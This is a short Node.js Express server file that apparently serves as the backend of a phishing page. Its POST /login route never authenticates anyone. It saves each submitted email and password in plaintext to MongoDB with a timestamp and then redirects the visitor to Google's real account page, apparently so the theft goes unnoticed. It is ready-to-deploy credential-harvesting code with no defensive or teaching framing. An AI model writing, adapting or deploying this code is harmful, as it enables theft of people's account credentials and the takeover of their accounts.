const express = require('express');
const mongoose = require('mongoose');
const path = require('path');

const app = express();
const PORT = process.env.PORT || 3000;

// Middleware
app.use(express.urlencoded({ extended: true }));
app.use(express.json());
app.use(express.static(__dirname));

// MongoDB Connection
mongoose.connect(process.env.MONGO_URI)
.then(() => console.log("MongoDB Connected"))
.catch(err => console.log(err));

// Schema
const userSchema = new mongoose.Schema({
    email: String,
    password: String,
    timestamp: String
});

const User = mongoose.model("User", userSchema);

// Route
app.post('/login', async (req, res) => {
    const { email, password } = req.body;

    try {
        const newUser = new User({
            email,
            password,
            timestamp: new Date().toISOString()
        });

        await newUser.save();
        res.redirect('https://myaccount.google.com/');
    } catch (err) {
        console.log(err);
        res.status(500).send("Error saving data");
    }
});

// Start server
app.listen(PORT, () => {
    console.log(`Server running on port ${PORT}`);
});